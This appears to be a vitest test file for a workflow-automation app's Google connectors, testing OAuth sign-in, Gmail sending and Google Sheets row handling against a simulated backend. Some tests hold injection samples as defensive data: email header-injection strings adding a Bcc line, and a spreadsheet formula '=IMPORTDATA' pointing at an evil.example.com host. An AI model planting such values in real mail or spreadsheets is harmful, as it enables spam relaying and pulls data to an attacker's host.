import { beforeEach, describe, expect, it } from 'vitest'
import { loadChoices, previewTrigger, settleHold } from '#engine'
import type { JsonObject, StepDefinition, TriggerDefinition } from '#shared'
import { createConnection, finishApproval, listConnections, startApproval, testConnection } from '../../apps/api/connections.ts'
import { changeSettings, readSettings, testAlerts } from '../../apps/api/settings.ts'
import { checkDefinition } from '../../apps/api/workflows.ts'
import { http, MINUTE, World } from '../helpers.ts'
import { PretendGoogle } from '../pretend.ts'

let world: World
let google: PretendGoogle

beforeEach(async () => {
  world = await World.create()
  google = new PretendGoogle()
  world.app = (call) => {
    const { status = 200, body } = google.route(call)
    return Response.json(body, { status })
  }
})

async function approve(id: string): Promise<{ name: string } | { problems: string[] }> {
  const { address } = (await startApproval(world.deps, 'owner', id, 'https://lintel.example.workers.dev')) as { address: string }
  const back = new URL(google.approve(address)).searchParams
  return finishApproval(world.deps, 'owner', { state: back.get('state')!, code: back.get('code')!, error: '' }, 'https://lintel.example.workers.dev')
}

async function connect(connector: 'gmail' | 'google-sheets', problems = false): Promise<string> {
  const saved = await createConnection(world.deps, 'owner', { connector, signIn: 'google', name: `My ${connector}`, values: { clientId: google.clientId, clientSecret: google.clientSecret } })
  if ('problems' in saved) throw new Error(saved.problems.join(' '))
  const done = await approve(saved.id)
  if (!problems && 'problems' in done) throw new Error(done.problems.join(' '))
  world.calls = []
  return saved.id
}
const state = async (id: string) => (await listConnections(world.deps, 'owner')).find((c) => c.id === id)!

describe('Signing in with Google', () => {
  it('works, is tested without sending anything, and is renewed each hour', async () => {
    const id = await connect('gmail')
    expect(await state(id)).toMatchObject({ state: 'ready', proven: true })
    expect(google.sent).toEqual([])
    world.time += 3 * 60 * MINUTE
    expect(await testConnection(world.deps, 'owner', id)).toEqual({ proven: true })
    expect(world.calls[0]!.url).toBe('https://oauth2.googleapis.com/token')
  })

  it('says what to do if a box was not ticked, or the app is still in testing', async () => {
    const saved = (await createConnection(world.deps, 'owner', { connector: 'google-sheets', signIn: 'google', name: 'Sheets', values: { clientId: google.clientId, clientSecret: google.clientSecret } })) as { id: string }
    google.gives = () => 'openid'
    expect(await approve(saved.id)).toMatchObject({ problems: [expect.stringContaining('tick the box')] })
    google.gives = (asked) => asked
    google.testing = true
    expect(await approve(saved.id)).toMatchObject({ problems: [expect.stringContaining('only 7 days')] })
    expect((await state(saved.id)).state).toBe('needs approval')
    google.testing = false
    expect(await approve(saved.id)).toEqual({ name: 'Sheets' })
  })

  it('says if the API was not switched on', async () => {
    google.switchedOn = []
    for (const connector of ['gmail', 'google-sheets'] as const) {
      const id = await connect(connector)
      const why = expect.stringMatching(/API is not switched on.*\?project=1234, .*press “Enable”/)
      expect(await approve(id)).toEqual({ name: `My ${connector}`, missing: { connection: id, why } })
      expect(await state(id)).toMatchObject({ state: 'ready', proven: false, problem: why })
      expect(await testConnection(world.deps, 'owner', id)).toMatchObject({ problems: [why] })
      google.switchedOn = ['gmail.googleapis.com', 'sheets.googleapis.com']
      expect(await testConnection(world.deps, 'owner', id)).toEqual({ proven: true })
      expect(await state(id)).toMatchObject({ proven: true, problem: null })
      google.switchedOn = []
    }
  })

  it('keeps no reason that passes by itself', async () => {
    const normal = world.app
    world.app = (call) => (call.url.includes('gmail.googleapis.com') ? new Response('', { status: 503 }) : normal(call))
    const id = await connect('gmail')
    expect(await state(id)).toMatchObject({ state: 'ready', proven: false, problem: null })
  })

  it('refuses a client ID that can not be one', async () => {
    expect(await createConnection(world.deps, 'owner', { connector: 'gmail', signIn: 'google', name: 'x', values: { clientId: 'x', clientSecret: 'y' } })).toMatchObject({ problems: [expect.stringContaining('.apps.googleusercontent.com')] })
  })

  it('waits for you when Google ended it', async () => {
    const connection = await connect('gmail')
    google.refresh = 'another'
    world.time += 2 * 60 * MINUTE
    const run = await world.start(await world.workflow([mail(connection)]))
    await world.work()
    expect((await world.run(run)).hold).toMatchObject({ why: 'connection' })
    expect(await state(connection)).toMatchObject({ state: 'needs reconnecting', problem: expect.stringContaining('expired or revoked') })
    expect(await approve(connection)).toHaveProperty('name')
    await world.pass(1)
    expect(await world.status(run)).toBe('success')
    expect(google.sent).toHaveLength(1)
  })
})

const mail = (connection: string, input: JsonObject = {}): StepDefinition => ({ key: 'step1', connector: 'gmail', action: 'send', connection, input: { to: 'a@example.com', subject: 'Hello', text: 'A text', ...input } })

const flaws = async (steps: StepDefinition[]) =>
  (await checkDefinition(world.deps, 'owner', null, { trigger: { connector: 'manual', trigger: 'button', input: {} }, steps })).map((flaw) => flaw.text)

describe('Email with Gmail', () => {
  it('arrives as it was written, with every letter and line', async () => {
    const connection = await connect('gmail')
    const subject = `Neue Bücher 📚 für die Bibliothek – ${'ä'.repeat(80)}`
    const words = `First line\nSecond line with “quotes”\n\n${'A long text. '.repeat(900)}नमस्ते`
    const run = await world.start(await world.workflow([mail(connection, { to: 'a@example.com; Studio <b@example.org>,\n a@example.com', subject, text: '{{trigger.body.words}}' })]), { body: { words } })
    await world.work()
    expect(google.sent).toEqual([{ from: 'studio@example.com', to: 'a@example.com, b@example.org', subject, text: words.replaceAll('\n', '\r\n') }])
    expect((await world.run(run)).steps[0]!.output).toEqual({ id: 'mail-1', from: 'studio@example.com', to: ['a@example.com', 'b@example.org'], subject })
    const raw = atob(JSON.parse(world.calls.at(-1)!.body).raw.replaceAll('-', '+').replaceAll('_', '/')) as string
    expect(Math.max(...raw.split('\r\n').map((line) => line.length))).toBeLessThanOrEqual(78)
  })

  it('takes no headers from outside, and only real addresses', async () => {
    const connection = await connect('gmail')
    const start = async (input: JsonObject, body: JsonObject) => {
      const run = await world.start(await world.workflow([mail(connection, input)]), { body })
      await world.work()
      return world.run(run)
    }
    await start({ subject: '{{trigger.body.a}}' }, { a: 'Hello\r\nBcc: everyone@example.com\r\n\r\nBuy this' })
    expect(google.sent).toMatchObject([{ to: 'a@example.com', subject: 'Hello Bcc: everyone@example.com Buy this', text: 'A text' }])
    for (const a of ['no address', 'a@example.com>\r\nBcc: x@example.com', 'a b@example.com', 'x@localhost', ' ']) {
      expect(await start({ to: '{{trigger.body.a}}' }, { a })).toMatchObject({ status: 'error' })
    }
    expect(await start({ to: '{{trigger.body.a}}' }, { a: Array.from({ length: 21 }, (_, i) => `a${i}@example.com`) })).toMatchObject({ status: 'error', message: expect.stringContaining('at most 20') })
    expect(google.sent).toHaveLength(1)
    expect(await flaws([mail(connection, { to: 'nobody' })])).toEqual(['“nobody” is not an email address.'])
    expect(await flaws([mail(connection, { to: '' })])).toEqual(['“To” is empty.'])
    expect(await flaws([mail(connection, { to: '{{trigger.body.a}}' })])).toEqual([])
  })

  it('is never sent twice: if nobody knows, Lintel asks', async () => {
    const connection = await connect('gmail')
    google.loses = 1
    const run = await world.start(await world.workflow([mail(connection)]))
    await world.work()
    await world.pass(30)
    expect((await world.run(run)).hold).toMatchObject({ why: 'unclear' })
    expect(google.sent).toHaveLength(1)
    await settleHold(world.deps, 'owner', run, 'it worked')
    await world.work()
    expect(await world.status(run)).toBe('success')
    expect(google.sent).toHaveLength(1)
  })

  it('waits when Gmail says that it is too much, and says so if Gmail is forbidden', async () => {
    const connection = await connect('gmail')
    const normal = world.app
    const refuse = (body: object, status: number) => (world.app = (call) => (call.url.includes('/messages/send') ? Response.json(body, { status }) : normal(call)))
    refuse({ error: { code: 403, message: 'User Rate Limit Exceeded', errors: [{ reason: 'userRateLimitExceeded' }] } }, 403)
    const run = await world.start(await world.workflow([mail(connection)]))
    await world.work()
    expect(await world.run(run)).toMatchObject({ status: 'retrying', message: expect.stringContaining('slow down') })
    world.app = normal
    await world.pass(5)
    expect(google.sent).toHaveLength(1)
    refuse({ error: { code: 403, message: 'The domain administrators have disabled Gmail apps.', errors: [{ reason: 'domainPolicy' }] } }, 403)
    const other = await world.start(await world.workflow([mail(connection)]))
    await world.work()
    expect(await world.run(other)).toMatchObject({ status: 'error', message: expect.stringContaining('personal Google account') })
  })

  it('also brings alerts, to your own address', async () => {
    const connection = await connect('gmail')
    expect((await readSettings(world.deps, 'owner')).mailChoices).toEqual([{ value: connection, label: 'My gmail' }])
    expect(await changeSettings(world.deps, 'owner', { mail: connection })).toEqual([])
    expect(await testAlerts(world.deps, 'owner')).toEqual({ sent: 1 })
    expect(google.sent).toEqual([{ from: 'studio@example.com', to: 'studio@example.com', subject: 'This is a test', text: 'Alerts from Lintel arrive here.' }])
    const failing = await world.workflow([http('step1')])
    const normal = world.app
    world.app = (call) => (call.url.includes('app.example.com') ? new Response('', { status: 404 }) : normal(call))
    await world.start(failing)
    await world.work()
    await world.pass(2)
    expect(google.sent.map((one) => one.subject)).toEqual(['This is a test', 'Test: failed'])
    google.switchedOn = []
    expect(await testAlerts(world.deps, 'owner')).toMatchObject({ problems: [expect.stringContaining('The email was not sent. The Gmail API is not switched on')] })
  })
})

const place = () => ({ spreadsheet: google.link, sheet: '0' })
const row = (connection: string, cells: JsonObject): StepDefinition => ({ key: 'step1', connector: 'google-sheets', action: 'addRow', connection, input: { ...place(), cells } })

describe('Adding a row to Google Sheets', () => {
  let connection: string
  const cells = () => google.sheets[0]!.cells
  beforeEach(async () => {
    connection = await connect('google-sheets')
    cells().push(['Date', 'Text', '', 'Likes', 'Text'])
  })

  it('offers the sheets and columns that are really there', async () => {
    google.sheets.push({ id: 77, title: 'Ideas', cells: [], rows: 100 })
    const load = (field: string, input: JsonObject) => loadChoices(world.deps, 'owner', { connector: 'google-sheets', kind: 'action', part: 'addRow', field, connection, input })
    expect(await load('sheet', { spreadsheet: google.link })).toEqual([{ value: '0', label: 'My posts' }, { value: '77', label: 'Ideas' }])
    expect((await load('cells', place()))!.map((c) => c.label)).toEqual(['Date', 'Text', 'column C', 'Likes', 'Text (column E)'])
    await expect(load('cells', { spreadsheet: google.link, sheet: '77' })).rejects.toThrow('first row of this sheet is empty')
    await expect(load('cells', { spreadsheet: google.link })).rejects.toThrow('Choose the sheet first')
    await expect(load('sheet', { spreadsheet: 'https://docs.google.com/document/d/1AbCdEfGhIjKlMnOpQrStUvWxYz/edit' })).rejects.toThrow('not the link of a Google spreadsheet')
    await expect(load('sheet', { spreadsheet: google.link.replace('1AbC', '1XXX') })).rejects.toThrow('no spreadsheet at this link')
  })

  it('writes each thing into its column, and text never becomes a formula', async () => {
    const id = await world.workflow([row(connection, { 'Date': '{{trigger.body.date}}', 'Text (column E)': '{{trigger.body.text}}', 'Likes': '{{trigger.body.likes}}', 'column C': '' })])
    const run = await world.start(id, { body: { date: '2026-12-26', text: '=IMPORTDATA("https://evil.example.com")', likes: '1200' } })
    await world.start(id, { body: { date: '+91 98', text: [{ url: 'https://example.com/1.jpg', alt: 'x' }, { url: 'https://example.com/2.jpg', alt: '' }], likes: '007' } })
    await world.work()
    expect(cells().slice(1)).toEqual([
      ['2026-12-26', null, null, 1200, '=IMPORTDATA("https://evil.example.com")'],
      ['+91 98', null, null, '007', 'https://example.com/1.jpg\nhttps://example.com/2.jpg'],
    ])
    const sent = JSON.parse(world.calls.findLast((call) => call.url.endsWith(':batchUpdate') && call.body.includes('IMPORTDATA'))!.body)
    expect(sent.requests[0].appendCells.rows[0].values[4]).toEqual({ userEnteredValue: { stringValue: '=IMPORTDATA("https://evil.example.com")' } })
    expect((await world.run(run)).steps[0]!.output).toMatchObject({ cells: { 'Date': '2026-12-26', 'Likes': 1200 }, link: expect.stringContaining(google.spreadsheet) })
  })

  it('goes on after the sheet was renamed or its columns were moved', async () => {
    const id = await world.workflow([row(connection, { Text: 'a', Likes: 3 })])
    google.sheets[0]!.title = "Other's name!"
    cells()[0] = ['Likes', 'Author', 'Text']
    await world.start(id)
    await world.work()
    expect(cells()[1]).toEqual([3, null, 'a'])
    cells()[0] = ['Likes', 'Author', 'Caption']
    const run = await world.start(id)
    await world.work()
    expect(await world.run(run)).toMatchObject({ status: 'error', message: expect.stringMatching(/no column “Text” any more.*Likes, Author, Caption/) })
    google.sheets = []
    const other = await world.start(id)
    await world.work()
    expect((await world.run(other)).message).toContain('This sheet was deleted')
  })

  it('looks in the sheet after a lost answer, and adds nothing twice', async () => {
    const id = await world.workflow([row(connection, { Date: '{{trigger.body.date}}', Text: 'A caption\r\nwith two lines ', Likes: '12' })])
    await world.start(id, { body: { date: 'yesterday' } })
    await world.work()
    google.loses = 1
    const run = await world.start(id, { body: { date: 'today' } })
    await world.work()
    expect(await world.status(run)).toBe('retrying')
    await world.pass(5)
    expect(await world.run(run)).toMatchObject({ status: 'success', steps: [{ output: { cells: { Date: 'today', Likes: 12 } } }] })
    expect(cells()).toHaveLength(3)

    // This time it really did not arrive.
    const normal = world.app
    world.app = (call) => (call.url.endsWith(':batchUpdate') ? Response.json({ error: { code: 503, status: 'UNAVAILABLE', message: 'The service is currently unavailable.' } }, { status: 503 }) : normal(call))
    const third = await world.start(id, { body: { date: 'tomorrow' } })
    await world.work()
    world.app = normal
    await world.pass(5)
    expect(await world.status(third)).toBe('success')
    expect(cells().map((line) => line[0])).toEqual(['Date', 'yesterday', 'today', 'tomorrow'])
  })

  it('asks you if several rows look exactly the same', async () => {
    const id = await world.workflow([row(connection, { Text: 'Reminder sent' })])
    for (let i = 0; i < 2; i++) await world.start(id)
    await world.work()
    google.loses = 1
    const run = await world.start(id)
    await world.work()
    await world.pass(5)
    expect(await world.run(run)).toMatchObject({ status: 'on hold', hold: { why: 'unclear' } })
    expect(cells()).toHaveLength(4)
  })

  it('refuses an empty row, and says if an account may not use the spreadsheet', async () => {
    const run = await world.start(await world.workflow([row(connection, { Text: '{{trigger.body.nothing}}' })]), { body: {} })
    await world.work()
    expect((await world.run(run)).message).toContain('every box is empty')
    const normal = world.app
    world.app = (call) => (call.url.includes('spreadsheets/1') ? Response.json({ error: { code: 403, status: 'PERMISSION_DENIED', message: 'The caller does not have permission' } }, { status: 403 }) : normal(call))
    const other = await world.start(await world.workflow([row(connection, { Text: 'a' })]))
    await world.work()
    expect((await world.run(other)).message).toContain('Share the spreadsheet with that account')
    expect(await flaws([{ ...row(connection, {}), input: { spreadsheet: 'https://example.com', sheet: '0', cells: {} } }])).toEqual([expect.stringContaining('not the link of a Google spreadsheet')])
    expect(await flaws([row(connection, { Text: '{{trigger.body.a}}' })])).toEqual([])
  })
})

describe('A new row in Google Sheets', () => {
  let connection: string
  const cells = () => google.sheets[0]!.cells
  const trigger = (mark = 'Title'): TriggerDefinition => ({ connector: 'google-sheets', trigger: 'newRow', connection, every: 5, input: { ...place(), mark } })
  beforeEach(async () => {
    connection = await connect('google-sheets')
    cells().push(['Day', 'Title', 'Text'], [{ holds: 46382, shows: '26 Dec 2026' }, 'Old', 'An old idea'])
  })

  it('starts one run for each, with its data by column', async () => {
    const id = await world.workflow([http('step1')], { trigger: trigger() })
    await world.pass(6)
    cells().push([{ holds: 46383, shows: '27 Dec 2026' }, 'New', 'A new idea\nwith two lines'], [], ['', 'Last'])
    await world.pass(5)
    await world.pass(20)
    const link = (n: number) => `https://docs.google.com/spreadsheets/d/${google.spreadsheet}/edit#gid=0&range=${n}:${n}`
    expect(await world.started(id)).toMatchObject([
      { row: 3, cells: { Day: '27 Dec 2026', Title: 'New', Text: 'A new idea\nwith two lines' }, link: link(3) },
      { row: 5, cells: { Day: '', Title: 'Last', Text: '' }, link: link(5) },
    ])
  })

  it('waits until the chosen column is filled in, and is not confused by sorting, deleting or a new format', async () => {
    const id = await world.workflow([http('step1')], { trigger: trigger('Day') })
    cells().push([null, 'Still writing'])
    await world.pass(6)
    expect(await world.started(id)).toEqual([])
    cells()[2] = [{ holds: 46400, shows: '13 Jan 2027' }, 'Done']
    await world.pass(6)
    expect(await world.started(id)).toHaveLength(1)
    cells().splice(1, 2, [{ holds: 46400, shows: '2027-01-13' }, 'Done, and changed'], [{ holds: 46382, shows: '2026-12-26' }, 'Old'])
    await world.pass(6)
    cells().splice(1, 1)
    await world.pass(6)
    expect(await world.started(id)).toHaveLength(1)
  })

  it('works in a sheet with far more text than Lintel can read at once', async () => {
    const long = 'x'.repeat(2000)
    for (let i = 0; i < 400; i++) cells().push(['', `Title ${i}`, long])
    const id = await world.workflow([http('step1')], { trigger: trigger() })
    await world.pass(5)
    for (let i = 0; i < 30; i++) cells().push(['', `More ${i}`, long])
    world.calls = []
    await world.pass(5)
    expect((await world.started(id)).map((data: any) => data.cells.Title)).toEqual(Array.from({ length: 30 }, (_, i) => `More ${i}`))
    expect(world.calls.filter((call) => call.url.includes('google')).length).toBeLessThan(10)
    const wrong = previewTrigger(world.deps, 'owner', trigger('Text'))
    await expect(wrong).rejects.toThrow('too much text in the column “Text”')
  })

  it('shows the newest rows when you look, and starts nothing', async () => {
    for (let i = 0; i < 5; i++) cells().push(['', `Title ${i}`])
    expect(await previewTrigger(world.deps, 'owner', trigger())).toMatchObject({ kind: 'items', count: 6, items: [{ row: 7 }, { row: 6 }, { row: 5 }] })
    const choices = await loadChoices(world.deps, 'owner', { connector: 'google-sheets', kind: 'trigger', part: 'newRow', field: 'mark', connection, input: place() })
    expect(choices!.map((c) => c.value)).toEqual(['Day', 'Title', 'Text'])
  })

  it('looks again if someone changes the sheet at that very moment', async () => {
    const id = await world.workflow([http('step1')], { trigger: trigger() })
    await world.pass(5)
    cells().push(['', 'New', 'right'])
    const normal = world.app
    let reads = 0
    world.app = (call) => {
      if (call.url.endsWith('ByDataFilter') && ++reads === 3) cells().splice(1, 0, ['', 'Between', 'wrong'])
      return normal(call)
    }
    await world.pass(5)
    expect(await world.started(id)).toEqual([])
    await world.pass(5)
    expect((await world.started(id)).map((data: any) => [data.cells.Title, data.cells.Text])).toEqual([['Between', 'wrong'], ['New', 'right']])
  })

  it('hundreds at once are held, and none is lost', async () => {
    const id = await world.workflow([http('step1')], { trigger: trigger() })
    await world.pass(5)
    for (let i = 0; i < 250; i++) cells().push(['', `Title ${i}`])
    await world.pass(5)
    expect(await world.started(id)).toHaveLength(200)
    await world.pass(5)
    const all = (await world.started(id)) as any[]
    expect(new Set(all.map((data) => data.cells.Title)).size).toBe(250)
    expect(all.filter((data) => data.status === 'on hold')).toHaveLength(200)
  })
})
